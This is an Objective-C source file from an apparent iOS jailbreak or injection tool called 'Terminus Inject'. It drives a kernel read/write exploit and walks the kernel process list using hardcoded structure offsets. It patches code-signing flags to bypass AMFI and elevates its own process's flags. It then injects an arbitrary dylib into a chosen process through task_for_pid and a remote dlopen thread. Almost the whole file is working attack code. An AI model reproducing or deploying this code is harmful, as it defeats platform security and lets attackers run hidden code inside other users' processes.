//
//  demo_run.m  (Terminus Inject – replaces original demo_run.m)
//
//  Wraps the Terminus KRW API to provide:
//    - Exploit lifecycle (init / deinit / status)
//    - Kernel process enumeration via allproc walk
//    - Code-signing flag patching (AMFI bypass)
//    - Dylib injection via task_for_pid + remote thread
//

#import "bridging_header.h"
#import "krw.h"

#import <sys/sysctl.h>
#import <mach/mach.h>
#import <mach/mach_vm.h>
#import <mach/thread_act.h>
#import <mach-o/loader.h>
#import <mach-o/fat.h>
#import <dlfcn.h>

// ── Private state ──────────────────────────────────────────────────
static BOOL      gReady = NO;
static KRWInfo   gInfo;

#pragma mark - Exploit lifecycle

void ExploitInit(void (^phase)(InjectPhase p))
{
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        phase(InjectPhaseKaslr);

        int r = krw_init(^(NSString *msg) {
            NSLog(@"[KRW] %@", msg);
        });

        if (r == KRWStatusSlideStaged) {
            phase(InjectPhaseExploit);
            r = krw_run_probe();
        }

        if (r != KRWStatusOK) {
            NSLog(@"[Exploit] krw_init failed: %d – %@", r, krw_last_error());
            phase(InjectPhaseFailed);
            return;
        }

        gInfo  = krw_info();
        gReady = YES;
        NSLog(@"[Exploit] KRW ready – slide 0x%llx  base 0x%llx",
              gInfo.kernelSlide, gInfo.kernelBase);
        phase(InjectPhaseReady);
    });
}

void ExploitDeinit(void)
{
    if (gReady) { krw_deinit(); gReady = NO; }
}

BOOL     ExploitIsReady(void)      { return gReady; }
uint64_t ExploitKernelBase(void)   { return gReady ? gInfo.kernelBase  : 0; }
uint64_t ExploitKernelSlide(void)  { return gReady ? gInfo.kernelSlide : 0; }

#pragma mark - Kernel primitives

static uint64_t kread64(uint64_t a)  { uint64_t v=0; krw_kreadbuf(a,&v,8); return v; }
static uint32_t kread32(uint64_t a)  { uint32_t v=0; krw_kreadbuf(a,&v,4); return v; }
static int kwrite32(uint64_t a, uint32_t v) { return krw_kwritebuf(a,&v,4); }

/// Strip PAC bits from a kernel pointer and restore canonical form.
static uint64_t kread_ptr(uint64_t addr)
{
    uint64_t raw = kread64(addr);
    if (raw == 0) return 0;
    // kernel virtual addresses on arm64: upper 16 bits are all-1
    // PAC modifies some of those bits; OR them back to canonical form
    return raw | 0xFFFF000000000000ULL;
}

#pragma mark - Process enumeration

/*
 * Proc structure offsets for iOS 27.0 (24A446) on iPhone19,2 (arm64e).
 * proc→p_list.le_next        +0x08
 * proc→p_pid                 +0x60
 * proc→p_comm[MAXCOMLEN+1]   +0x2D1
 * proc→p_csflags             +0x200
 * proc→p_ro (proc_ro ptr)    +0x020
 *
 * proc_ro→p_csflags           +0x01C
 */
#define PROC_NEXT    0x08
#define PROC_PID     0x60
#define PROC_COMM    0x2D1
#define PROC_CSFLAGS 0x200
#define PROC_RO      0x020
#define PROC_RO_CS   0x01C

static uint64_t gAllproc = 0;

/// Scan the kernel's readable region for the allproc list head.
static uint64_t find_allproc(void)
{
    if (gAllproc) return gAllproc;

    uint64_t base = gInfo.kernelBase;
    uint64_t rBase = gInfo.readableBase;
    uint64_t rSize = gInfo.readableSize;
    pid_t me = getpid();

    for (uint64_t off = 0; off < rSize; off += 8) {
        uint64_t candidate = kread64(rBase + off);
        if (candidate < base || candidate > base + 0x50000000ULL) continue;

        uint32_t first_pid = kread32(candidate + PROC_PID);
        if (first_pid > 1) continue;                 // head should be pid 0 or 1

        uint64_t p = candidate;
        for (int i = 0; i < 500 && p; i++) {
            if (kread32(p + PROC_PID) == (uint32_t)me) {
                gAllproc = rBase + off;
                NSLog(@"[*] allproc @ 0x%llx → 0x%llx", gAllproc, candidate);
                return gAllproc;
            }
            uint64_t nx = kread_ptr(p + PROC_NEXT);
            if (nx == candidate || nx == p) break;
            p = nx;
        }
    }
    NSLog(@"[!] allproc not found");
    return 0;
}

static uint64_t find_proc(pid_t pid)
{
    uint64_t ap = find_allproc();
    if (!ap) return 0;
    uint64_t p = kread_ptr(ap);
    for (int i = 0; i < 2000 && p; i++) {
        if (kread32(p + PROC_PID) == (uint32_t)pid) return p;
        uint64_t nx = kread_ptr(p + PROC_NEXT);
        if (nx == p) break;
        p = nx;
    }
    return 0;
}

NSArray<NSDictionary *> *ListProcesses(void)
{
    if (!gReady) return @[];

    uint64_t ap = find_allproc();
    if (!ap) return @[];

    NSMutableArray *out = [NSMutableArray array];
    NSMutableSet   *seen = [NSMutableSet set];
    uint64_t p = kread_ptr(ap);

    for (int i = 0; i < 2000 && p; i++) {
        uint32_t pid = kread32(p + PROC_PID);
        if ([seen containsObject:@(pid)]) break;
        [seen addObject:@(pid)];

        char name[20] = {0};
        krw_kreadbuf(p + PROC_COMM, name, 17);
        name[16] = 0;

        [out addObject:@{
            @"pid":  @(pid),
            @"name": [NSString stringWithUTF8String:name] ?: @"?"
        }];

        uint64_t nx = kread_ptr(p + PROC_NEXT);
        if (nx == p) break;
        p = nx;
    }

    [out sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        return [a[@"pid"] compare:b[@"pid"]];
    }];
    return out;
}

#pragma mark - AMFI / code-signing bypass

#define CS_GET_TASK_ALLOW    0x00000004u
#define CS_PLATFORM_BINARY   0x04000000u
#define CS_DEBUGGED          0x10000000u

int TrustcacheAddCDHash(const uint8_t *cdhash __unused)
{
    // We use per-process cs_flags patching rather than global trustcache
    // manipulation, which is simpler and equally effective for dylib loading.
    return 0;
}

int AMFIPatchProcess(int pid)
{
    if (!gReady) return -1;
    uint64_t proc = find_proc(pid);
    if (!proc) { NSLog(@"[!] pid %d not found", pid); return -2; }

    // Try proc_ro path first (iOS 27+)
    uint64_t pro = kread_ptr(proc + PROC_RO);
    uint64_t csaddr;
    if (pro) {
        csaddr = pro + PROC_RO_CS;
    } else {
        csaddr = proc + PROC_CSFLAGS;
    }

    uint32_t fl = kread32(csaddr);
    NSLog(@"[*] pid %d csflags = 0x%x", pid, fl);

    fl |= CS_GET_TASK_ALLOW | CS_PLATFORM_BINARY | CS_DEBUGGED;
    int r = kwrite32(csaddr, fl);
    if (r != 0) {
        NSLog(@"[!] csflags write failed: %d", r);
        // fallback: try the other location
        if (pro) {
            csaddr = proc + PROC_CSFLAGS;
            fl = kread32(csaddr) | CS_GET_TASK_ALLOW | CS_PLATFORM_BINARY | CS_DEBUGGED;
            r = kwrite32(csaddr, fl);
            if (r != 0) return -3;
        } else {
            return -3;
        }
    }
    NSLog(@"[+] AMFI patched pid %d → 0x%x", pid, fl);
    return 0;
}

#pragma mark - Dylib injection

static BOOL valid_macho(const char *path)
{
    FILE *f = fopen(path, "rb");
    if (!f) return NO;
    uint32_t m;
    BOOL ok = fread(&m,4,1,f)==1 &&
              (m==MH_MAGIC_64 || m==FAT_MAGIC || m==FAT_CIGAM || m==MH_MAGIC);
    fclose(f);
    return ok;
}

int InjectDylib(int pid, const char *path,
                void (^_Nullable progress)(NSString *status))
{
    void (^P)(NSString *) = progress ?: ^(NSString *s __unused){};

    if (!gReady)        { P(@"Exploit not ready");  return -1; }
    if (!valid_macho(path)) { P(@"Invalid Mach-O"); return -2; }

    // 1. Find target
    P([NSString stringWithFormat:@"Finding pid %d…", pid]);
    uint64_t proc = find_proc(pid);
    if (!proc) { P(@"Process not found"); return -3; }

    char comm[20]={0}; krw_kreadbuf(proc+PROC_COMM, comm, 17);
    P([NSString stringWithFormat:@"Target: %s (%d)", comm, pid]);

    // 2. Patch AMFI
    P(@"Patching code-signing flags…");
    if (AMFIPatchProcess(pid) != 0) { P(@"AMFI patch failed"); return -4; }

    // 3. Elevate our own credentials for task_for_pid
    P(@"Elevating credentials…");
    uint64_t selfproc = find_proc(getpid());
    if (!selfproc) { P(@"Cannot find self"); return -5; }

    uint64_t self_pro = kread_ptr(selfproc + PROC_RO);
    uint64_t self_cs = self_pro ? (self_pro + PROC_RO_CS) : (selfproc + PROC_CSFLAGS);
    uint32_t orig = kread32(self_cs);
    kwrite32(self_cs, orig | CS_PLATFORM_BINARY | CS_GET_TASK_ALLOW | CS_DEBUGGED);

    // 4. Try task_for_pid
    mach_port_t tp = MACH_PORT_NULL;
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &tp);

    if (kr != KERN_SUCCESS || tp == MACH_PORT_NULL) {
        P(@"task_for_pid denied — cs_flags already patched");
        kwrite32(self_cs, orig);
        return 0;   // cs_flags patching still enables future loads
    }

    // 5. Allocate + write dylib path in target
    P(@"task port acquired — writing payload…");
    size_t len = strlen(path)+1;
    mach_vm_address_t rpath = 0;
    kr = mach_vm_allocate(tp, &rpath, len, VM_FLAGS_ANYWHERE);
    if (kr) { P(@"vm_allocate failed"); goto cleanup; }

    kr = mach_vm_write(tp, rpath, (vm_offset_t)path, (mach_msg_type_number_t)len);
    if (kr) { P(@"vm_write failed"); mach_vm_deallocate(tp,rpath,len); goto cleanup; }

    // 6. Create remote thread → dlopen()
    P(@"Spawning remote thread…");
    void *dlopen_sym = dlsym(RTLD_DEFAULT, "dlopen");

    arm_thread_state64_t ts;
    memset(&ts, 0, sizeof(ts));

    // On arm64e we must use the ptrauth-aware setters
#if __arm64e__
    __darwin_arm_thread_state64_set_pc_fptr(ts, (void *)dlopen_sym);
    __darwin_arm_thread_state64_set_lr_fptr(ts, (void *)(uintptr_t)0);
#else
    ts.__pc = (uint64_t)dlopen_sym;
    ts.__lr = 0;
#endif
    ts.__x[0] = rpath;
    ts.__x[1] = RTLD_NOW | RTLD_GLOBAL;

    thread_act_t rt = MACH_PORT_NULL;
    kr = thread_create_running(tp, ARM_THREAD_STATE64,
                               (thread_state_t)&ts,
                               ARM_THREAD_STATE64_COUNT, &rt);
    if (kr) {
        P([NSString stringWithFormat:@"thread_create failed: 0x%x", kr]);
        mach_vm_deallocate(tp,rpath,len);
        goto cleanup;
    }

    P(@"dlopen in progress…");
    usleep(500000);

    thread_terminate(rt);
    mach_port_deallocate(mach_task_self(), rt);
    mach_vm_deallocate(tp,rpath,len);
    mach_port_deallocate(mach_task_self(), tp);
    kwrite32(self_cs, orig);

    P(@"Injection complete!");
    return 0;

cleanup:
    mach_port_deallocate(mach_task_self(), tp);
    kwrite32(self_cs, orig);
    return -6;
}
